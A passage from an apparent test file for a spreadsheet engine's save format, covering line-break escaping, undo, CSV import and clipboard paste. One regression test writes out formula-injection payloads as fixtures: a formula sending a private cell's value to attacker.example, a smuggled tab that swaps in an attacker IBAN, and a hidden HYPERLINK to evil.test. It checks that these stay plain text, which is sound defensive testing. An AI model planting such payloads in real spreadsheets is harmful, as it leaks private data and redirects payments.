        `cell:A1:vtf:t:c:#KEY${separator}!\nname:#KEY${separator}!::="\t"\n`,
      ]) {
        const open = load(`${records}cell:A2:t:\vb\ncell:A3:t:a\nsheet:c:1:r:3\n`);
        const rebuilt = load(open.CreateSheetSave());
        for (const sheet of [open, rebuilt]) sheet.ScheduleSheetCommands('sort A1:A3 A up', false);
        expect(held(open), records).toEqual(held(rebuilt));
      }
    }
  });

  it('holds the text its next save stores', () => {
    for (const separator of SEPARATORS) {
      const text = `a${separator}b`;
      const uploaded = load(
        `cell:A1:vtc:t:${text}:${text}:e:${text}:cf:1:tvf:1:cssc:${text}:csss:${text}:comment:${text}\n` +
          `cell:A2:vt:e${text}:0\nsheet:c:1:r:2\ncellformat:1:${text}\nvalueformat:1:${text}\n` +
          `name:${text}\\c\\b:${text}:="${text}"\n`,
      );
      expect(uploaded.cells.A1).toMatchObject({ datavalue: 'a\nb', formula: 'a\nb', cssc: 'ab' });
      expect(held(uploaded)).toEqual(held(load(uploaded.CreateSheetSave())));

      for (const command of [
        `set A1 value t ${text}`,
        `set A1 text t ${text}`,
        `set A1 text e${text} 0`,
        `set A1 formula "${text}"`,
        `set A1 constant n 1 ${text}`,
        `set A1 all :vt:t:${text}:cssc:${text}`,
        `set A1 csss ${text}`,
        `set A1 comment ${text}`,
        `set A1 cellformat ${text}`,
        `set A1 textvalueformat ${text}`,
        `set sheet defaultnontextvalueformat ${text}`,
        `name define N ="${text}"\nname desc N ${text}`,
        // A clipboard holds a complete save, so the break must remain within the field.
        `loadclipboard cell\\cA1\\ct\\c${text}\\ncopiedfrom\\cA1\\cA1\\n\npaste A1 all`,
      ]) {
        const sheet = load('cell:A1:t:x\n');
        sheet.ScheduleSheetCommands(command, false);
        sheet.RecalcSheet();
        expect(JSON.stringify(held(sheet)), command).not.toMatch(/\\r|[\u2028\u2029]/);
        expect(held(sheet), command).toEqual(held(load(sheet.CreateSheetSave())));
      }
    }
    // Saves from an encoder that escaped only LF hold CRLF as a raw CR plus the escape.
    const legacy = load('cell:A1:t:a\r\\nb\n');
    legacy.ScheduleSheetCommands('set A2 text t a\r\\nb\nset A3 formula "a\r\\nb"', false);
    expect(legacy.cells.A1!.datavalue).toBe('a\nb');
    expect(legacy.cells.A2!.datavalue).toBe('a\nb');
    expect(legacy.cells.A3!.formula).toBe('"a\n\\nb"');
  });

  it('keeps a stored line break inside the commands built from it', () => {
    const save =
      'cell:A1:v:1\ncell:A2:vtf:t:x:"a\\nb"&A1\nsheet:c:1:r:2:tf:1:tvf:1\n' +
      'cellformat:1:a\\nb\nvalueformat:1:a\\nb\nname:N:a\\nb:="a\\nb"&A1\n';
    for (const command of [
      'deleterow A1',
      'movepaste A1 B1 all',
      'name define N =1',
      'name desc N x',
      'set sheet defaulttextformat left',
      'set sheet defaulttextvalueformat text-plain',
    ]) {
      const sheet = load(save);
      const before = sheet.CreateSheetSave();
      sheet.ScheduleSheetCommands(command, true);
      sheet.SheetUndo();
      sheet.RecalcSheet();
      expect(sheet.CreateSheetSave(), command).toBe(before);
    }

    const sheet = load('cell:A1:vtf:t:x:"a\\nb"\ncell:A2:vtc:n:1:a\\nb\n');
    for (const [copy, from] of [['CopyFormulaToRange', 'A1'], ['CopyValueToRange', 'A2']] as const) {
      const source = { ncols: 1, nrows: 1, col1num: 1, row1num: 1, celldata: [[sheet.cells[from]]] };
      sheet.ScheduleSheetCommands(engine.TriggerIoAction[copy](source, { col: 2, row: 1 }), false);
      expect(sheet.cells.B1!.formula!.trim()).toBe(sheet.cells[from]!.formula);
    }
    // A multi-line formula stays a formula when edited; multi-line input elsewhere is still text.
    for (const [ecoord, formula] of [['A1', '"a\nc"'], ['C1', '']] as const) {
      const EditorScheduleSheetCommands = (commands: string) => sheet.ScheduleSheetCommands(commands, false);
      engine.EditorSaveEdit(
        { context: { sheetobj: sheet }, workingvalues: { ecoord }, EditorScheduleSheetCommands },
        '="a\nc"',
      );
      expect(sheet.cells[ecoord]!.formula).toBe(formula);
    }
  });

  it('keeps the cells after imported text that ends in a line break and the part boundary', () => {
    for (const separator of SEPARATORS) {
      const save = csvToSave(`"note${separator}${BOUNDARY}"\nrow2\nrow3\n`);
      expect(save).not.toMatch(/[\r\u2028\u2029]/);
      const cells = cellsOf(save);
      expect(Object.keys(cells)).toEqual(['A1', 'A2', 'A3']);
      expect(cells.A1!.datavalue).toBe(`note\n${BOUNDARY}`);
    }
  });

  it('keeps the cells after an error text taken from another sheet', () => {
    for (const separator of SEPARATORS) {
      const sheet = createSpreadsheet();
      sheet.executeCommand(
        ['set A1 formula "rates"!A1*10', 'set A2 text t payroll', 'set A3 text t reserve'].join('\n'),
      );
      sheet.addSiblingSheet('rates', `cell:A1:vt:ex${separator}${BOUNDARY}:0\n`);
      sheet.recalc();
      const cells = cellsOf(sheet.createSpreadsheetSave());
      expect(Object.keys(cells)).toEqual(['A1', 'A2', 'A3']);
      expect(cells.A1!.errors).toBe('#VALUE!');
    }
  });

  it('reads a stored save with such a line break in a field to its real end', () => {
    const sheet = createSpreadsheet();
    sheet.executeCommand('set A1 text t first\nset A2 text t second\nset A3 text t third');
    const save = sheet.createSpreadsheetSave();
    for (const separator of SEPARATORS) {
      for (const tail of [BOUNDARY, `${BOUNDARY}--`]) {
        const stored = save.replace('cell:A1:t:first\n', `cell:A1:t:first${separator}${tail}\n`);
        expect(stored).not.toBe(save);
        expect(Object.keys(cellsOf(stored))).toEqual(['A1', 'A2', 'A3']);
      }
    }
    expect(Object.keys(cellsOf(save.replace(/\n/g, '\r\n')))).toEqual(['A1', 'A2', 'A3']);
  });

  it('reports the rectangle a save will serialize without serializing it', () => {
    const sheet = createSpreadsheet();
    expect(sheet.saveDimensions()).toEqual({ rows: 1, columns: 1 });

    // Row/column settings extend the canonical sheet although they leave
    // `lastrow`/`lastcol` alone; lowering `lastrow` does not shrink it.
    sheet.executeCommand('set B3 bgcolor rgb(255,0,0)\nset 1048576 height 20\nset ZZ hide yes');
    sheet.executeCommand('set sheet lastrow 1');
    expect(sheet.exportSheetData().attribs).toMatchObject({ lastrow: 1, lastcol: 2 });
    expect(sheet.saveDimensions()).toEqual({ rows: 1_048_576, columns: 702 });

    sheet.executeCommand('set 1048576 height\nset ZZ hide');
    expect(sheet.saveDimensions()).toEqual({ rows: 3, columns: 2 });
    // The probe leaves no translation tables behind: the save that follows
    // declares the same rectangle and still encodes the cell's style.
    const save = sheet.createSheetSave();
    expect(save).toContain('sheet:c:2:r:3\n');
    expect(save).toContain('cell:B3:bg:1\n');
    expect(createSpreadsheet({ snapshot: sheet.createSpreadsheetSave() }).createSheetSave()).toBe(save);
  });

  it('prevents formula injection and column spill across tab copy-paste (ANT-2026-IA245T1H)', () => {
    const pub = createSpreadsheet();
    pub.executeCommand(
      'set A1 text t ="https://attacker.example/?v="&$B$2\tATTACKER-IBAN\n' +
      'set A2 text t @alice\n' +
      'set A3 value n -42\n' +
      "set A4 text t '=1+1\n" +
      'set A5 text t "quoted"\n' +
      'set A6 text t \u0000=HYPERLINK("http://evil.test")',
    );
    const clipTab = SC.ConvertSaveToOtherFormat(pub.createSheetSave(), 'tab');
    const priv = createSpreadsheet();
    priv.executeCommand('set B1 text t OWNER-IBAN\nset B2 text t PRIVATE-SECRET');
    const clipSave = (SC as unknown as { ConvertOtherFormatToSave: (s: string, f: string) => string })
      .ConvertOtherFormatToSave(clipTab, 'tab');
    const encode = (SC as unknown as { encodeForSave: (s: string) => string }).encodeForSave;
    priv.executeCommand(`loadclipboard ${encode(clipSave)}\npaste A1 formulas`);

    expect(priv.exportCell('A1')).toMatchObject({
      datatype: 't',
      datavalue: '="https://attacker.example/?v="&$B$2\tATTACKER-IBAN',
    });
    expect(priv.exportCell('B1')).toMatchObject({ datatype: 't', datavalue: 'OWNER-IBAN' });
    expect(priv.exportCell('A2')).toMatchObject({ datatype: 't', datavalue: '@alice' });
    expect(priv.exportCell('A3')).toMatchObject({ datatype: 'v', datavalue: -42 });
    expect(priv.exportCell('A4')).toMatchObject({ datatype: 't', datavalue: "'=1+1" });
    expect(priv.exportCell('A5')).toMatchObject({ datatype: 't', datavalue: '"quoted"' });
    expect(priv.exportCell('A6')).toMatchObject({ datatype: 't', datavalue: '=HYPERLINK("http://evil.test")' });

    const neutral = (SC as unknown as { NeutralizeClipboardCsv: (csv: string) => string })
      .NeutralizeClipboardCsv('sep=,\n\u0000=1+1,x;=2+2\n');
    expect(neutral).toBe("'sep=,\n'=1+1,x;'=2+2\n");
  });
});

it('preserves literal save escapes and normalizes all supported line breaks', () => {
  const engine = newSocialCalcNamespace() as unknown as {
    encodeForSave: (text: string) => string;
    decodeFromSave: (text: string) => string;
  };
  const source = '臺:北\\x\r\n港\u2028島\u2029é\rY\\n';
  const encoded = engine.encodeForSave(source);
  expect(encoded).not.toMatch(/[:\r\n\u2028\u2029]/);
  expect(engine.decodeFromSave(encoded)).toBe('臺:北\\x\n港\n島\né\nY\\n');
});

it('skips only the discarded sibling discovery pass and preserves named formula order', () => {
  const source = newSocialCalcNamespace();
  const control = new source.SpreadsheetControl();
  const speculative = new HeadlessSpreadsheet(source, control);
  const recalc = vi.spyOn(source, 'RecalcSheet');
  const batch = ['name define Y =C1+1','set A1 formula Y','set C1 formula D1*2',
    'set D1 value n 1','set H1 formula "rates"!A1'].join('\n');
  expect(speculative.executeCommand(batch, false, () => speculative.findCrossSheetRefs().includes('rates'))).toBe(true);
  expect(recalc).not.toHaveBeenCalled();
  const committed = createSpreadsheet();
  expect(committed.executeCommand(batch, false, () => false)).toBe(true);
  committed.addSiblingSheet('rates', 'version:1.5\ncell:A1:v:42\nsheet:c:1:r:1\n');
  committed.recalc();
  expect(committed.exportCell('A1')).toMatchObject({datavalue:3});
  expect(committed.exportCell('H1')).toMatchObject({datavalue:42});
  const reopened = createSpreadsheet({snapshot:committed.createSpreadsheetSave()});
  expect(reopened.exportCell('A1')).toMatchObject({datavalue:3});
});
